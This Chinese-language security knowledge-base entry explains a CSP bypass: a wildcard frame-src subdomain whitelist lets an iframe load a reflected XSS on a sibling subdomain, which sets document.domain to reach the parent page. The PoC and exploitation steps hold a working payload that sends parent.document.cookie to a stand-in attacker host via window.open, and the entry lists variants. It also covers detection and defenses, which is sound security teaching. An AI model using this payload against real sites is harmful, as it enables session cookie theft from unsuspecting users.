---
id: web-generic-xss-csp-frame-src-wildcard-subdomain-document-domain-parent-cookie
title: CSP frame-src 通配子域白名单 + 兄弟子域反射 XSS：iframe 子页 document.domain 设为父域同源后 window.open 带出 parent.document.cookie
type: scenario
domain: web
path: web/generic/xss
technique: csp-frame-src-wildcard-subdomain-document-domain-parent-cookie
tags:
- xss
- csp
- frame-src
- subdomain
- document-domain
- iframe
- cookie
- cross-origin
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-17'
updated: '2026-12-18'
verification:
  verified_by: V1361
  verified_at: '2026-12-18T14:08:03+08:00'
  notes: 已对照原文与截图（图 28/29/30 及 28 放大）核对：script-src 'self' 'sha256-...' 通配子域、frame-src http://*.子域（据正文）、iframe 打开兄弟子域 autofocus onfocus 反射点、onfocus 中 document.domain 设父域后 window.open 带出 parent.document.cookie；原文实测 alert(1) 成功与 nc 收到 flag，卡片占位域名改写一致；原文未展开说明父子同设 document.domain，卡片已标注为推断。未验证点：未实测 document.domain 行为。原文无受影响版本声明，未设 versions；无竞赛或题目名与来源信息。
url: /docs/web/generic/xss/web-generic-xss-csp-frame-src-wildcard-subdomain-document-domain-parent-cookie/
draft: false
kb_aliases:
- frame-src 通配子域 绕过
- CSP 子域白名单 + 子域 XSS
- document.domain 读 parent cookie
- 兄弟子域 反射 XSS 打主域
- frame-src wildcard subdomain
- 子域白名单 iframe 读父页面 cookie
---

## 一句话结论

当页面 CSP 为 `script-src 'self' 'sha256-...' https://*.example.com`（无 `unsafe-inline`）且 `frame-src http://*.example.com` 时，`frame-src` 通配子域把同父域下所有子域都放进 iframe 白名单：找一个存在反射型 XSS 的兄弟子域页面（如平台其它入口）当 iframe 目标，在子帧内执行 JS 并 `document.domain='example.com'` 与父页面同源后，`window.open('http://attacker/?${parent.document.cookie}')` 把父页面 Cookie 带出。

## 原理

- **CSP 通配子域 = 信任所有子域**：`script-src` 不含 `unsafe-inline` 时直接注入 script 不可行；但 `frame-src http://*.example.com` 允许 iframe 加载任意子域页面，等于把整个子域面变成可嵌入资源。
- **借兄弟子域的反射 XSS**：同父域另一入口（本例为另一关卡的 `autofocus onfocus` 反射点）存在反射型 XSS，把注入载荷放进它的 URL，让 iframe 打开它——JS 就在该子域页面自己的上下文执行（不受父页面 CSP 的 script-src 约束）。
- **跨子域仍异源**：父页面（aaa.example.com）与子帧（bbb.example.com）不同源，直接读 `parent.document.cookie` 会被同源策略拦截；在子帧页面里执行 `document.domain = 'example.com'` 把源放宽到父域。`document.domain` 同源判定要求父页面也设置为同一父域（原文未展开说明、直接实测成功，可推断同域页面原本就有该赋值）；之后 `parent.document.cookie` 可读。
- **外带**：`window.open('http://attacker/?${parent.document.cookie}')` 把父页面 Cookie 拼进 URL 查询串发出（原文 headless bot 未拦 window.open）。
- **效果**：不用在受 CSP 保护的父页面里执行脚本，也能借 iframe 内的同父子域 XSS 读走父页面（主域/上级页面）的 Cookie。

## 触发条件

- 目标页面存在 HTML 注入点（能把 q 作为 frame/iframe 的 src，或能插入 iframe）。
- CSP 的 `frame-src` 用通配符覆盖子域：`http://*.example.com`（`script-src` 不允许 inline 也不影响）。
- 同父域下存在攻击者可利用的反射型 XSS 子域页面（或攻击者可控的子域 HTML）。
- 浏览器仍支持 `document.domain` setter（Chromium 115+ 已移除；旧 Chrome/Firefox 可用）且父子页面被设成同一父域。
- 目标过滤允许 iframe 嵌套与跨子域导航；受害 Cookie 非 HttpOnly，或敏感数据在父页面 DOM 中。

## 利用步骤

1. 看响应头：`script-src 'self' 'sha256-...' https://*.example.com; frame-src http://*.example.com` → 确认 frame-src 通配子域。
2. 在外层页面注入 iframe 源指向兄弟子域上的反射点；在该子域页面把 payload 放进它的反射参数（如 `autofocus onfocus=...`）。
3. 子域 payload：`document.domain='example.com';window.open('http://attacker/?${parent.document.cookie}')`。
4. 外层页面加载 iframe 后子域页面执行 onfocus 事件，`document.domain` 设为父域 → 读 `parent.document.cookie` 并 `window.open` 外带。
5. 攻击者监听端口收到带父页面 Cookie 的 GET。

## PoC

```text
# 外层（受 CSP 保护页面）的 q 参数：指向兄弟子域上的反射型 XSS 页面
http://aaa.example.com/?q=http://bbb.example.com/?q=XSS%20autofocus%20onfocus=document.domain=`example.com`;window.open(`http://attacker.example:1234/?${parent.document.cookie}`)

# 页面实际渲染（示意）：
<iframe src="http://bbb.example.com/?q=XSS autofocus onfocus=document.domain=`example.com`;window.open(`http://attacker.example:1234/?${parent.document.cookie}`)">

# 响应头（原文实测，域名与 hash 以原文为准）：
Content-Security-Policy: script-src 'self' 'sha256-<hash>' https://*.example.com; frame-src http://*.example.com
```

## 变体与关联

- **document.domain 机制与前提**（双方同设、端口归一 null、Chromium 115+ 移除 setter）见 [[web-generic-xss-document-domain-relaxation-subdomain-xss-escalation]]。
- **其它 CSP frame-src 相关**：[[web-generic-xss-csp-same-origin-iframe-no-csp-dom-read]]（同源 iframe 无 CSP 可执行 DOM XSS）、[[web-generic-xss-iframe-thirdparty-host-js-redirect-dom-xss]]。
- **变体**：iframe 内若无 XSS，可用 `srcdoc`、子域上传的 HTML、开放重定向到 `javascript:`；若父页面未设 document.domain 则子帧赋值不够，可改 `postMessage` 或直接把兄弟子域当攻击面；`window.open` 被拦可换 `location=`/`new Image`。
- **边界**：`document.domain` 不放宽 scheme；跨父域（eTLD+1 不同）不可设；现代 Chromium 已不能靠它。

## 检测与防御

- 检测：`frame-src` 通配子域策略本身即风险配置；页面出现指向其它子域的 iframe；子域页面出现 `document.domain` 赋值；`window.open` 到外部带 cookie 的 URL。
- 防御：frame-src 白名单具体域名而非通配；子域页面杜绝反射型 XSS；移除 `document.domain` 用法（改 postMessage + 明确 origin 校验）；Cookie 加 HttpOnly/SameSite；不同信任级别的业务用不同注册域隔离。
- 审计：把 `*.example.com` 的所有子域都当作信任边界来评估。
